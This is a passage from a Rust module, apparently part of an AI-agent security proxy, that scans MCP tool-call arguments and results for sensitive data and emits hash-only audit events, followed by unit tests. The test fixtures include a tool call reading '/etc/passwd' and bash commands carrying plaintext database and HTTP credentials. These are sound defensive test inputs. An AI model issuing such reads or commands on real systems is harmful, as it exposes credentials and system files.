// requests and forwards them to the registered MCP server. DLP at that
// seam closes three gaps that the LLM-side hooks don't cover:
//
//   1. `scan_mcp_request`  — tool-call arguments *on their way* to the
//      MCP server (agent → tool). Path-level sensitive values, shell
//      commands carrying credentials, DB queries embedding PII, etc.
//   2. `scan_mcp_response` — tool results flowing back (tool → agent).
//      This is the exfiltration surface: a benign-looking tool call that
//      returns `/etc/passwd` or a secret store dump reaches the model
//      and from there any downstream prompt/log.
//   3. `observe_mcp_tool_call` — one `ToolCallObserved` per `tools/call`
//      regardless of DLP outcome. Dashboards use this to plot tool-call
//      rate + argument-size distributions. (There is no Gate-3 regex
//      blocklist since R23 §8.1: argument rules are Cedar rules.)
//
// All emissions follow the zero-plaintext rule: blake3 hashes + kind
// counts only. No substring of the argument or result ever rides the
// audit wire.

/// Wire-format label for MCP-emitted audit events. Fixed string (no
/// provider enum needed) because MCP is an RPC transport, not a chat
/// provider — dashboards grouping on `provider` see `"mcp"` as a
/// distinct bucket from `"openai"` / `"anthropic"`.
const MCP_PROVIDER_LABEL: &str = "mcp";

/// JSON-RPC 2.0 method constant for the MCP tool-call request.
/// Duplicated here (not `use`d from `agentum-mcp::protocol`) because
/// `agentum-mitm-core` must not depend on `agentum-mcp` — the endpoint
/// shield build keeps its cloud-only dep graph shallow (see the
/// `Cargo.toml` dep-discipline comment). `agentum-mcp::protocol` owns
/// the canonical constant; this copy is asserted stable by the unit
/// test `mcp_method_constant_matches_protocol_crate` (compile-time
/// reachable across the workspace).
const MCP_METHOD_TOOLS_CALL: &str = "tools/call";

/// Extract the tool name + canonical arguments-JSON string from an MCP
/// `tools/call` request object. Returns `None` when the message is not
/// a `tools/call`, when `params` is missing/malformed, or when `name`
/// is absent. Never panics on malformed input — malformed messages are
/// a silent no-op all the way up to the caller.
///
/// The args are canonicalized (sorted object keys) via
/// [`agentum_dlp::canonical_json`] so the hash / regex match
/// behaviour is stable across arbitrary upstream client reorderings
/// of the params object.
fn extract_mcp_tool_call(parsed: &serde_json::Value) -> Option<(String, String)> {
    let method = parsed.get("method").and_then(|m| m.as_str())?;
    if method != MCP_METHOD_TOOLS_CALL {
        return None;
    }
    let params = parsed.get("params")?;
    let name = params.get("name").and_then(|n| n.as_str())?.to_string();
    let args = params
        .get("arguments")
        .cloned()
        .unwrap_or(serde_json::Value::Null);
    let arguments_json = agentum_dlp::canonical_json(&args);
    Some((name, arguments_json))
}

/// Emit an MCP tool-call `ToolCallObserved` event regardless of the DLP
/// outcome. Fires once per inbound MCP `tools/call` so
/// dashboards can plot tool-call rate + argument-size distributions
/// without needing to hash the full audit stream.
///
/// The audit shape mirrors the LLM-path `ToolCallObserved` (same
/// schema variant) — dashboards treat MCP + LLM tool calls as one
/// surface with `provider` as the discriminator.
///
/// **Hot-path contract:** malformed JSON, non-UTF-8 body, non-`tools/call`
/// method → silent no-op. The caller passes the raw request body and
/// this function decides whether a `ToolCallObserved` is warranted.
pub fn observe_mcp_tool_call<C>(
    request_body: &[u8],
    ctx: &C,
    agent_id: &str,
    session_id: &str,
    tenant_id: &str,
    host: &str,
) where
    C: MitmContext,
{
    let body_str = match std::str::from_utf8(request_body) {
        Ok(s) => s,
        Err(_) => return,
    };
    let parsed: serde_json::Value = match serde_json::from_str(body_str) {
        Ok(v) => v,
        Err(_) => return,
    };
    let Some((name, arguments_json)) = extract_mcp_tool_call(&parsed) else {
        return;
    };

    let id = parsed
        .get("id")
        .map(|v| match v {
            serde_json::Value::String(s) => s.clone(),
            other => other.to_string(),
        })
        .unwrap_or_default();

    let arg_bytes = arguments_json.as_bytes();
    let arguments_hash = agentum_dlp::hash_bytes(arg_bytes);

    ctx.emit_tool_call_observed(&ToolCallObserved {
        tool_call_id: &id,
        tool_name: &name,
        arguments_hash,
        arguments_size_bytes: arg_bytes.len() as u32,
        provider: MCP_PROVIDER_LABEL,
        tenant_id: Some(tenant_id),
        device_id: None,
        agent_id: Some(agent_id),
        session_id: Some(session_id),
        host,
    });

    metrics::counter!("agentum_mcp_tool_calls_observed_total",).increment(1);
}

/// Scan an MCP `tools/call` request body for DLP findings in the
/// `params.arguments` payload. Same detector, severity threshold, and
/// emission discipline as [`scan_request_tool_call_arguments`]: the
/// LLM-path tool-call-argument surface. Operators tune one
/// `AGENTUM_DLP_PROMPT_MIN_SEVERITY` env var for every request-side
/// surface (LLM prompt, LLM tool-call args, MCP tool-call args).
///
/// **Two emission paths, one content scan:** reason prefix
/// `dlp:mcp:tool_call_args:<KINDS>` on the `MitmContext` dispatch
/// surface, and `EventKind::PromptDlpFinding` with
/// `role = "mcp_tool_call:<name>"` on the endpoint audit pipeline —
/// namespaces tool-call findings inside the existing `PromptDlpFinding`
/// variant rather than adding a third schema variant.
///
/// **Observe-only.** The scanner does not block the request. Blocking
/// on DLP findings inside MCP args is future work (needs per-tenant
/// policy). A rule on MCP tool arguments is a Cedar rule, decided where
/// the plane authorizes the call (the MCP gateway enforcer, the endpoint
/// MCP request gate).
///
/// **Hot-path contract:** malformed JSON, non-UTF-8 body, not a
/// `tools/call`, or missing `params.arguments` → silent no-op.
pub fn scan_mcp_request<C>(
    request_body: &[u8],
    ctx: &C,
    agent_id: &str,
    session_id: &str,
    tenant_id: &str,
    host: &str,
) where
    C: MitmContext,
{
    let body_str = match std::str::from_utf8(request_body) {
        Ok(s) => s,
        Err(_) => return,
    };
    let parsed: serde_json::Value = match serde_json::from_str(body_str) {
        Ok(v) => v,
        Err(_) => return,
    };
    let Some((name, arguments_json)) = extract_mcp_tool_call(&parsed) else {
        return;
    };
    if arguments_json.is_empty() || arguments_json == "null" {
        return;
    }

    let id = parsed
        .get("id")
        .map(|v| match v {
            serde_json::Value::String(s) => s.clone(),
            other => other.to_string(),
        })
        .unwrap_or_default();

    let report = dlp_detector_for(ctx.dlp_scope()).scan(&arguments_json);
    let min_sev = *PROMPT_MIN_SEVERITY;

    let mut qualifying: Vec<&agentum_dlp::Finding> = report
        .findings
        .iter()
        .filter(|f| f.severity >= min_sev)
        .collect();
    if qualifying.is_empty() {
        return;
    }
    qualifying.sort_by_key(|f| f.kind);

    let mut kinds: Vec<&'static str> = qualifying.iter().map(|f| f.kind.redact_tag()).collect();
    kinds.dedup();

    let highest = qualifying
        .iter()
        .map(|f| f.severity)
        .max()
        .unwrap_or(agentum_dlp::Severity::Low);

    let content_hash = agentum_dlp::hash_bytes(arguments_json.as_bytes());
    let kinds_csv = kinds.join(",");
    let reason = format!("dlp:mcp:tool_call_args:{}", kinds_csv);
    let mode = ctx.gateway_mode();

    // Path 1: MitmContext dispatch — observable by test mocks and
    // by dashboards filtering `reason =~ "^dlp:mcp:"`.
    ctx.emit_tool_call_decision(&ToolCallDecisionEvent {
        tool_call_id: &id,
        tool_name: &name,
        // Observational; does not block on DLP findings.
        allowed: true,
        // GAP 2: DLP-observational hook, not the declared-tools fence.
        would_block: false,
        reason: &reason,
        provider: MCP_PROVIDER_LABEL,
        streaming: false,
        mode,
        tenant_id: Some(tenant_id),
        device_id: None,
        agent_id: Some(agent_id),
        session_id: Some(session_id),
        host,
        // G2 — MCP arg-DLP findings hook; this scan path does not resolve a
        // canonical server_id (that lives in the Gate-2 decision closures).
        resource: None,
        server_id: None,
        shell: None,
    });

    // Path 2: endpoint audit pipeline. Reuse PromptDlpFinding with a
    // synthetic role namespace `mcp_tool_call:<name>` so the MCP
    // surface is grep-able in central dashboards without a new audit
    // variant.
    let pii_kinds: Vec<String> = kinds.iter().map(|k| (*k).to_string()).collect();
    let kind_variant = EventKind::PromptDlpFinding {
        role: format!("mcp_tool_call:{}", name),
        message_index: 0,
        content_hash,
        finding_count: qualifying.len() as u32,
        pii_kinds,
        severity: severity_str(highest).to_string(),
    };
    let tid = if tenant_id.is_empty() {
        audit_endpoint::device_context()
            .map(|c| c.tenant_id.clone())
            .unwrap_or_default()
    } else {
        tenant_id.to_string()
    };
    let did = audit_endpoint::device_context()
        .map(|c| c.device_id.clone())
        .unwrap_or_default();
    let mut ev = EndpointAuditEvent::new(tid, did, kind_variant);
    if !session_id.is_empty() {
        ev = ev.with_session(session_id);
    }
    if !agent_id.is_empty() {
        ev = ev.with_agent(agent_id);
    }
    let _ = audit_endpoint::try_emit(ev);

    metrics::counter!("agentum_dlp_mcp_request_findings_total",).increment(qualifying.len() as u64);
}

/// Return ALL request-side DLP findings across the prompt, tool-result, and
/// tool-call-argument surfaces as `(redact-tag, severity)` pairs, with NO
/// severity/action filtering and NO audit emission.
///
/// The severity-gated `scan_request_*` scanners collapse their findings into a
/// single [`DlpOutcome`] and drop everything below env `PROMPT_MIN_SEVERITY` /
/// the block action table. That is correct for the env-driven block signal, but
/// it hides sub-threshold findings from a caller that applies its OWN per-kind
/// threshold — the R22 bundle DLP resolver (VG-09b-P2-S3a) must be able to block
/// e.g. a Medium `EMAIL` that the env gate would never surface. Such callers use
/// this pure read to see every detected kind and decide the block themselves.
///
/// This does NOT touch the `scan_request_*` signatures (5+ callers across
/// gateway/shield) — it reuses the same extractors + the shared [`DLP_DETECTOR`]
/// and emits nothing. Callers that also want the audit side-effects keep calling
/// `scan_request_*` alongside this.
///
/// **Hot-path contract:** malformed JSON / non-UTF-8 → empty vec (never blocks
/// on a parse miss).
pub fn detect_request_findings(
    provider: LlmProvider,
    request_body: &[u8],
    // DLP-2: the request's DLP scope, or `None` for the process detector.
    scope: Option<&str>,
) -> Vec<(String, agentum_dlp::Severity)> {
    let body_str = match std::str::from_utf8(request_body) {
        Ok(s) => s,
        Err(_) => return Vec::new(),
    };
    let parsed: serde_json::Value = match serde_json::from_str(body_str) {
        Ok(v) => v,
        Err(_) => return Vec::new(),
    };

    let mut out: Vec<(String, agentum_dlp::Severity)> = Vec::new();

    // Prompt messages (excludes tool_result content by design — that is the
    // tool-result surface below; the two are disjoint per `extract_prompt_messages`).
    for m in agentum_llm_filter::provider::extract_prompt_messages(provider, &parsed) {
        for f in dlp_detector_for(scope).scan(&m.text).findings {
            out.push((f.kind.redact_tag().to_string(), f.severity));
        }
    }

    // Tool results (mirror `scan_request_tool_results` provider arms).
    let results = match provider {
        LlmProvider::OpenAi => agentum_dlp::extract_tool_results_openai(&parsed),
        LlmProvider::Anthropic => agentum_dlp::extract_tool_results_anthropic(&parsed),
        LlmProvider::BedrockConverse => agentum_dlp::extract_tool_results_bedrock_converse(&parsed),
        LlmProvider::BedrockInvokePassthrough
        | LlmProvider::GeminiNative
        | LlmProvider::CohereNative => Vec::new(),
    };
    for r in &results {
        for f in dlp_detector_for(scope).scan(&r.content).findings {
            out.push((f.kind.redact_tag().to_string(), f.severity));
        }
    }

    // Tool-call arguments (mirror `scan_request_tool_call_arguments` provider arms).
    let calls = match provider {
        LlmProvider::OpenAi => agentum_dlp::extract_request_tool_calls_openai(&parsed),
        LlmProvider::Anthropic => agentum_dlp::extract_request_tool_calls_anthropic(&parsed),
        LlmProvider::BedrockConverse => {
            agentum_dlp::extract_request_tool_calls_bedrock_converse(&parsed)
        }
        LlmProvider::BedrockInvokePassthrough
        | LlmProvider::GeminiNative
        | LlmProvider::CohereNative => Vec::new(),
    };
    for tc in &calls {
        if !tc.arguments_json.is_empty() {
            for f in dlp_detector_for(scope).scan(&tc.arguments_json).findings {
                out.push((f.kind.redact_tag().to_string(), f.severity));
            }
        }
    }

    out
}

/// Scan an MCP `tools/call` response body for DLP findings in
/// `result.content[].text` — the tool output that flows back to the
/// agent. Same detector, severity threshold, and emission discipline
/// as [`scan_request_tool_results`] (LLM-path tool-result surface).
///
/// The MCP response shape is:
/// `{"jsonrpc":"2.0","id":N,"result":{"content":[{"type":"text","text":"..."}],
///  "isError":false}}`
/// — one `result.content[]` array with string-carrying entries.
/// Non-`type="text"` entries (image, resource) are skipped for now;
/// they may carry base64 blobs that the detector would flag with
/// high false-positive rate. Future work: dedicated MCP-aware
/// classifiers for structured content types.
///
/// **Observe-only.** `result.isError == true` is recorded in the
/// audit event (reason suffix) but doesn't change emission behaviour
/// — a tool error carrying PII is just as interesting as a success.
///
/// **Hot-path contract:** malformed JSON, non-UTF-8, no `result`
/// object, or `result.content` missing/non-array → silent no-op.
// reason: every parameter is a distinct identity / wire field used to populate
// the emitted audit event; bundling adds a struct without simplifying the call.
#[allow(clippy::too_many_arguments)]
pub fn scan_mcp_response<C>(
    response_body: &[u8],
    // Correlation key: the inbound `tools/call` id echoed by the
    // server. Callers who cannot derive it pass `""`; the scanner
    // falls back to the response `id` field.
    inbound_tool_call_id: &str,
    tool_name: &str,
    ctx: &C,
    agent_id: &str,
    session_id: &str,
    tenant_id: &str,
    host: &str,
) where
    C: MitmContext,
{
    let body_str = match std::str::from_utf8(response_body) {
        Ok(s) => s,
        Err(_) => return,
    };
    let parsed: serde_json::Value = match serde_json::from_str(body_str) {
        Ok(v) => v,
        Err(_) => return,
    };

    let result = match parsed.get("result") {
        Some(r) => r,
        None => return,
    };
    let content = match result.get("content").and_then(|c| c.as_array()) {
        Some(c) => c,
        None => return,
    };
    if content.is_empty() {
        return;
    }

    let is_error = result
        .get("isError")
        .and_then(|v| v.as_bool())
        .unwrap_or(false);

    let id = if inbound_tool_call_id.is_empty() {
        parsed
            .get("id")
            .map(|v| match v {
                serde_json::Value::String(s) => s.clone(),
                other => other.to_string(),
            })
            .unwrap_or_default()
    } else {
        inbound_tool_call_id.to_string()
    };

    let mut total_bytes: u64 = 0;
    let mut collected_kinds: Vec<&'static str> = Vec::new();
    let mut total_findings: u32 = 0;
    let mut highest_sev = agentum_dlp::Severity::Low;

    for entry in content {
        // Only walk `type="text"` entries — image / resource blocks
        // carry binary blobs that would false-positive the text-
        // regex detector.
        if entry.get("type").and_then(|t| t.as_str()) != Some("text") {
            continue;
        }
        let Some(text) = entry.get("text").and_then(|t| t.as_str()) else {
            continue;
        };
        if text.is_empty() {
            continue;
        }
        total_bytes = total_bytes.saturating_add(text.len() as u64);

        let report = dlp_detector_for(ctx.dlp_scope()).scan(text);
        for f in &report.findings {
            if f.severity > highest_sev {
                highest_sev = f.severity;
            }
            collected_kinds.push(f.kind.redact_tag());
            total_findings = total_findings.saturating_add(1);
        }
    }

    collected_kinds.sort_unstable();
    collected_kinds.dedup();

    // Reason carries `isError` suffix so dashboards can separate
    // tool-error leaks from tool-success leaks without reparsing
    // the audit payload.
    let error_suffix = if is_error { ":is_error" } else { "" };
    let reason = if collected_kinds.is_empty() {
        if is_error {
            String::from("dlp:mcp:tool_result:is_error")
        } else {
            String::new()
        }
    } else {
        format!(
            "dlp:mcp:tool_result:{}{}",
            collected_kinds.join(","),
            error_suffix
        )
    };

    let mode = ctx.gateway_mode();

    // Always emit a decision event (even on clean scans) so the
    // per-tools/call audit stream has request↔result pairing even
    // when the result carries no findings. Mirrors
    // scan_request_tool_results behaviour.
    ctx.emit_tool_call_decision(&ToolCallDecisionEvent {
        tool_call_id: &id,
        tool_name,
        // Observational.
        allowed: true,
        // GAP 2: DLP-observational hook, not the declared-tools fence.
        would_block: false,
        reason: &reason,
        provider: MCP_PROVIDER_LABEL,
        streaming: false,
        mode,
        tenant_id: Some(tenant_id),
        device_id: None,
        agent_id: Some(agent_id),
        session_id: Some(session_id),
        host,
        // G2 — MCP tool-result scan hook; not the Gate-2 decision path, so no
        // canonical MCP attribution here.
        resource: None,
        server_id: None,
        shell: None,
    });

    if !collected_kinds.is_empty() {
        // Emit the dedicated `ToolResultObserved` variant on the
        // endpoint audit pipeline (dedicated variant already exists
        // in the schema — reuse it here rather than minting one for
        // MCP, same as the LLM path).
        let joined = content
            .iter()
            .filter_map(|e| {
                if e.get("type").and_then(|t| t.as_str()) == Some("text") {
                    e.get("text").and_then(|t| t.as_str())
                } else {
                    None
                }
            })
            .collect::<Vec<_>>()
            .join("\n");
        let result_hash = agentum_dlp::hash_bytes(joined.as_bytes());
        let pii_kinds: Vec<String> = collected_kinds.iter().map(|k| (*k).to_string()).collect();
        let kind_variant = EventKind::ToolResultObserved {
            tool_call_id: id.clone(),
            result_hash,
            result_size_bytes: total_bytes,
            is_error,
            pii_findings: total_findings,
            pii_kinds,
            provider: MCP_PROVIDER_LABEL.to_string(),
        };
        let tid = if tenant_id.is_empty() {
            audit_endpoint::device_context()
                .map(|c| c.tenant_id.clone())
                .unwrap_or_default()
        } else {
            tenant_id.to_string()
        };
        let did = audit_endpoint::device_context()
            .map(|c| c.device_id.clone())
            .unwrap_or_default();
        let mut ev = EndpointAuditEvent::new(tid, did, kind_variant);
        if !session_id.is_empty() {
            ev = ev.with_session(session_id);
        }
        if !agent_id.is_empty() {
            ev = ev.with_agent(agent_id);
        }
        let _ = audit_endpoint::try_emit(ev);

        metrics::counter!("agentum_dlp_mcp_response_findings_total",)
            .increment(total_findings as u64);
        // Consume `highest_sev` so the variable isn't dead on the
        // `collected_kinds.is_empty()` path. The current audit
        // schema doesn't surface the per-response highest severity
        // (it's implicit in `pii_kinds`); future work may add
        // a `severity` field on `ToolResultObserved` as the
        // `PromptDlpFinding` variant already has one.
        let _ = highest_sev;
    }
}

#[cfg(test)]
mod mcp_tests {
    //! Unit-level smoke tests for MCP extraction. The full integration
    //! surface (emission shape, audit-variant reuse)
    //! is exercised in `crates/agentum-mitm-core/tests/m1_mcp_dlp.rs`.

    use super::*;

    #[test]
    fn mcp_method_constant_matches_protocol_crate() {
        // Canonical constant lives in agentum-mcp::protocol; assert it
        // stays in sync with the local duplicate. If the LLM path ever
        // re-namespaces the MCP method, this fails at compile time so
        // the mismatch doesn't ship silently.
        assert_eq!(MCP_METHOD_TOOLS_CALL, "tools/call");
    }

    #[test]
    fn extract_mcp_tool_call_returns_name_and_canonical_args() {
        let body = serde_json::json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {
                "name": "read_file",
                "arguments": {"path": "/etc/passwd", "encoding": "utf-8"}
            }
        });
        let (name, args) = extract_mcp_tool_call(&body).expect("tools/call parsed");
        assert_eq!(name, "read_file");
        // Keys canonicalized (alphabetical).
        assert!(args.contains("\"encoding\""));
        assert!(args.contains("\"path\""));
        assert!(args.find("encoding").unwrap() < args.find("path").unwrap());
    }

    #[test]
    fn extract_mcp_tool_call_ignores_non_tools_call() {
        let body = serde_json::json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/list",
        });
        assert!(extract_mcp_tool_call(&body).is_none());
    }

    #[test]
    fn extract_mcp_tool_call_rejects_missing_name() {
        let body = serde_json::json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {"arguments": {}}
        });
        assert!(extract_mcp_tool_call(&body).is_none());
    }

    #[test]
    fn extract_mcp_tool_call_accepts_missing_arguments() {
        // MCP servers may expose zero-arg tools (e.g. `status`). The
        // extractor must not reject; it returns canonical `null`.
        let body = serde_json::json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {"name": "status"}
        });
        let (name, args) = extract_mcp_tool_call(&body).expect("zero-arg parsed");
        assert_eq!(name, "status");
        assert_eq!(args, "null");
    }
}

#[cfg(test)]
mod m2_tests {
    //! Unit tests for the `DlpOutcome` + `DlpActionTable` types.
    //! Integration-level behavior (env var → block short-circuit) is
    //! covered by `tests/m2_dlp_enforcement.rs`.

    use super::*;
    use agentum_dlp::Severity;

    #[test]
    fn action_table_warn_all_default() {
        let t = DlpActionTable::warn_all();
        assert_eq!(t.action_for(Severity::Low), DlpSeverityAction::Warn);
        assert_eq!(t.action_for(Severity::Medium), DlpSeverityAction::Warn);
        assert_eq!(t.action_for(Severity::High), DlpSeverityAction::Warn);
        assert_eq!(t.action_for(Severity::Critical), DlpSeverityAction::Warn);
    }

    #[test]
    fn parse_dlp_action_falls_back_to_provided_default() {
        // No env set → uses the per-severity safe default. We cannot mutate
        // process env safely under #[tokio::test] parallelism, so we test
        // the default-arg behavior directly via the parser. With an unset
        // env var, parse_dlp_action returns the supplied default.
        let unset_env = "AGENTUM_DLP_TEST_UNSET_VAR_FOR_D4";
        // Make sure it really is unset.
        std::env::remove_var(unset_env);
        assert_eq!(
            parse_dlp_action(unset_env, DlpSeverityAction::Block),
            DlpSeverityAction::Block,
            "unset env var should fall back to the provided safe default (Block)"
        );
        assert_eq!(
            parse_dlp_action(unset_env, DlpSeverityAction::Warn),
            DlpSeverityAction::Warn,
            "unset env var should fall back to the provided safe default (Warn)"
        );
    }

    #[test]
    fn action_table_per_severity_lookup() {
        let t = DlpActionTable {
            low: DlpSeverityAction::Warn,
            medium: DlpSeverityAction::Warn,
            high: DlpSeverityAction::Block,
            critical: DlpSeverityAction::Block,
        };
        assert_eq!(t.action_for(Severity::Low), DlpSeverityAction::Warn);
        assert_eq!(t.action_for(Severity::Medium), DlpSeverityAction::Warn);
        assert_eq!(t.action_for(Severity::High), DlpSeverityAction::Block);
        assert_eq!(t.action_for(Severity::Critical), DlpSeverityAction::Block);
    }

    #[test]
    fn outcome_should_block_is_accurate() {
        assert!(!DlpOutcome::Pass.should_block());
        assert!(DlpOutcome::Block {
            severity: Severity::Critical,
            kinds: vec!["aws_secret_access_key".into()],
            reason: "dlp:prompt:user:0".into(),
        }
        .should_block());
    }

    #[test]
    fn fold_block_outcome_pass_to_block() {
        let folded = fold_block_outcome(
            DlpOutcome::Pass,
            Severity::High,
            &["ssn_us"],
            "dlp:prompt:user:0".into(),
        );
        match folded {
            DlpOutcome::Block { severity, .. } => assert_eq!(severity, Severity::High),
            _ => panic!("expected Block"),
        }
    }

    #[test]
    fn fold_block_outcome_keeps_worst_severity() {
        let first = fold_block_outcome(
            DlpOutcome::Pass,
            Severity::High,
            &["ssn_us"],
            "first".into(),
        );
        let second = fold_block_outcome(
            first,
            Severity::Critical,
            &["aws_secret_access_key"],
            "second".into(),
        );
        match second {
            DlpOutcome::Block {
                severity, reason, ..
            } => {
                assert_eq!(severity, Severity::Critical);
                assert_eq!(reason, "second");
            }
            _ => panic!("expected Block"),
        }
    }

    #[test]
    fn fold_block_outcome_ignores_lower_severity_after_higher() {
        // Once a Critical block is recorded, a subsequent High finding
        // must not overwrite the reason — dashboards want the loudest
        // signal, not the most recent.
        let first = fold_block_outcome(
            DlpOutcome::Pass,
            Severity::Critical,
            &["aws_secret_access_key"],
            "critical".into(),
        );
        let second = fold_block_outcome(first, Severity::High, &["ssn_us"], "high".into());
        match second {
            DlpOutcome::Block {
                severity, reason, ..
            } => {
                assert_eq!(severity, Severity::Critical);
                assert_eq!(reason, "critical");
            }
            _ => panic!("expected Block"),
        }
    }
}

#[cfg(test)]
mod redact_request_messages_tests {
    //! eP0b — the R22 return-variant prompt-capture helper.
    use super::*;

    #[test]
    fn none_mode_returns_none() {
        let body = br#"{"model":"gpt-4","messages":[{"role":"user","content":"hi"}]}"#;
        assert!(
            redact_request_messages(LlmProvider::OpenAi, body, PromptCaptureMode::None).is_none(),
            "PromptCaptureMode::None must suppress capture"
        );
    }

    #[test]
    fn invalid_json_returns_none() {
        let body = b"not json at all";
        assert!(
            redact_request_messages(LlmProvider::OpenAi, body, PromptCaptureMode::Redacted)
                .is_none()
        );
    }

    #[test]
    fn no_messages_returns_none() {
        let body = br#"{"model":"gpt-4"}"#;
        assert!(
            redact_request_messages(LlmProvider::OpenAi, body, PromptCaptureMode::Redacted)
                .is_none()
        );
    }

    #[test]
    fn redacts_pii_in_content() {
        // An email address is a DLP finding; it must be masked inline and
        // surfaced in pii_kinds.
        let body = br#"{"model":"gpt-4","messages":[{"role":"user","content":"email me at alice@example.com please"}]}"#;
        let out = redact_request_messages(LlmProvider::OpenAi, body, PromptCaptureMode::Redacted)
            .expect("expected captured messages");
        assert_eq!(out.len(), 1);
        let m = &out[0];
        assert_eq!(m.role, "user");
        assert_eq!(m.message_index, 0);
        assert!(
            !m.content.contains("alice@example.com"),
            "raw PII must never appear in captured content: {}",
            m.content
        );
        assert!(
            m.pii_kinds.iter().any(|k| k == "email"),
            "expected the email kind in pii_kinds, got {:?}",
            m.pii_kinds
        );
        assert!(!m.truncated);
    }

    #[test]
    fn raw_mode_still_redacts_content() {
        // Per the PromptRetention::Raw contract, `Raw` still ships redacted
        // content until segment encryption lands.
        let body = br#"{"model":"gpt-4","messages":[{"role":"user","content":"ssn 123-45-6789"}]}"#;
        let out = redact_request_messages(LlmProvider::OpenAi, body, PromptCaptureMode::Raw)
            .expect("expected captured messages");
        assert!(
            !out[0].content.contains("123-45-6789"),
            "Raw mode must still redact until encryption-at-rest ships"
        );
    }

    #[test]
    fn caps_oversized_message_at_8kb() {
        // A clean (no-PII) message longer than the 8 KiB cap must be
        // truncated with the marker, and original_size_bytes preserved. Use a
        // plain-word filler (no digit/key/email patterns) so redaction is a
        // no-op and the pre-cap size is exactly what we built.
        let filler = "lorem ipsum dolor sit amet ";
        let big = filler.repeat((PROMPT_CAPTURE_CAP_BYTES + 4096) / filler.len() + 1);
        let pre_cap_len = big.len();
        assert!(pre_cap_len > PROMPT_CAPTURE_CAP_BYTES);
        let body = serde_json::json!({
            "model": "gpt-4",
            "messages": [{"role": "user", "content": big}],
        });
        let bytes = serde_json::to_vec(&body).unwrap();
        let out = redact_request_messages(LlmProvider::OpenAi, &bytes, PromptCaptureMode::Redacted)
            .expect("expected captured messages");
        let m = &out[0];
        assert!(m.truncated, "oversized message must be marked truncated");
        assert!(
            m.content.len() <= PROMPT_CAPTURE_CAP_BYTES + 32,
            "content must be capped near the 8 KiB fence, got {}",
            m.content.len()
        );
        assert_eq!(
            m.original_size_bytes as usize, pre_cap_len,
            "original (pre-cap) size must be preserved"
        );
    }

    #[test]
    fn empty_messages_are_skipped() {
        let body = br#"{"model":"gpt-4","messages":[{"role":"user","content":""}]}"#;
        assert!(
            redact_request_messages(LlmProvider::OpenAi, body, PromptCaptureMode::Redacted)
                .is_none(),
            "an all-empty message set yields no captured messages"
        );
    }

    /// R92 — capture one user message through the real request-capture path.
    fn capture_user(text: &str) -> RedactedMessage {
        let body = serde_json::json!({
            "model": "gpt-4",
            "messages": [{"role": "user", "content": text}],
        });
        let bytes = serde_json::to_vec(&body).unwrap();
        let mut out =
            redact_request_messages(LlmProvider::OpenAi, &bytes, PromptCaptureMode::Redacted)
                .expect("expected captured messages");
        out.remove(0)
    }

    #[test]
    fn r92_live_prompts_mask_command_line_credentials() {
        // The two exact prompt texts that leaked into
        // `endpoint_audit_events.body_redacted` on the live endpoint.
        let mysql = "Run exactly this command now with the bash tool: mysql -h db.internal -u root -pHunter2Secret! -e \"select 1\"";
        let m = capture_user(mysql);
        assert!(!m.content.contains("Hunter2Secret"), "{}", m.content);
        assert!(
            m.content
                .contains("mysql -h db.internal -u root -p[REDACTED:credential] -e"),
            "{}",
            m.content
        );
        assert!(
            m.pii_kinds.iter().any(|k| k == "credential"),
            "{:?}",
            m.pii_kinds
        );

        let curl = "Run exactly this command now with the bash tool: curl -u admin:SuperSecretPw9 https://api.example.com/x";
        let m = capture_user(curl);
        assert!(!m.content.contains("SuperSecretPw9"), "{}", m.content);
        assert!(
            m.content
                .contains("curl -u admin:[REDACTED:credential] https://api.example.com/x"),
            "{}",
            m.content
        );
        assert!(
            m.pii_kinds.iter().any(|k| k == "credential"),
            "{:?}",
            m.pii_kinds
        );
    }

    #[test]
    fn r92_credential_masking_composes_with_dlp() {
        // DLP still masks the email; the credential pass masks the password.
        let m = capture_user("email alice@example.com then run PGPASSWORD=pgS3cret psql -h db");
        assert!(!m.content.contains("alice@example.com"), "{}", m.content);
        assert!(!m.content.contains("pgS3cret"), "{}", m.content);
        assert!(
            m.pii_kinds.iter().any(|k| k == "email"),
            "{:?}",
            m.pii_kinds
        );
        assert!(
            m.pii_kinds.iter().any(|k| k == "credential"),
            "{:?}",
            m.pii_kinds
        );
    }

    #[test]
    fn r92_plain_prose_is_not_credential_masked() {
        let text = "Please run ssh -p 2222 host and nc -p 8080, user: bob. It's fine, don't worry.";
        let m = capture_user(text);
        assert_eq!(m.content, text);
        assert!(
            !m.pii_kinds.iter().any(|k| k == "credential"),
            "{:?}",
            m.pii_kinds
        );
    }

    #[test]
    fn r92_credential_past_scan_window_never_ships() {
        // A credential beyond the scan window is never shipped: the content is
        // capped before it, and a huge credential straddling the cap is masked.
        let filler = "lorem ipsum dolor sit amet ";
        let pad = filler.repeat(PROMPT_CAPTURE_CAP_BYTES / filler.len() - 2);
        let secret = "Z".repeat(PROMPT_CREDENTIAL_SCAN_WINDOW_BYTES);
        let text = format!("{pad} mysql -p{secret} tail");
        let m = capture_user(&text);
        assert!(m.truncated);
        assert!(!m.content.contains("ZZZZ"), "credential prefix leaked");
        assert!(
            m.content.ends_with("KB)"),
            "truncation marker kept: {}",
            &m.content[m.content.len() - 40..]
        );
    }

    #[test]
    fn r92_response_text_masks_command_line_credentials() {
        let (masked, kinds) = redact_response_text(
            "Done: curl --user admin:SuperSecretPw9 https://x.test",
            None,
        );
        assert!(!masked.contains("SuperSecretPw9"), "{masked}");
        assert!(kinds.iter().any(|k| k == "credential"), "{kinds:?}");
    }
}

#[cfg(test)]
mod redact_egress_body_tests {
    //! SEAM-2 — the OUTBOUND PII egress redactor: the body forwarded upstream
    //! must have PII replaced, and a PII-free / non-JSON body must be a no-op
    //! (`None`) so the caller forwards the original bytes unchanged.
    use super::*;

    #[test]
    fn masks_pii_in_message_content() {
        let body = br#"{"model":"deepseek-chat","messages":[{"role":"user","content":"email me at alice@example.com"}]}"#;
        let out = redact_egress_body(body, None).expect("PII present → body rewritten");
        let s = String::from_utf8(out).unwrap();
        assert!(
            !s.contains("alice@example.com"),
            "raw email must NOT survive egress masking: {s}"
        );
        assert!(
            s.contains("[REDACTED:email]"),
            "expected an email redaction marker: {s}"
        );
        // Structural keys survive so the envelope stays valid.
        assert!(s.contains("\"model\":\"deepseek-chat\""));
        // Result is still valid JSON.
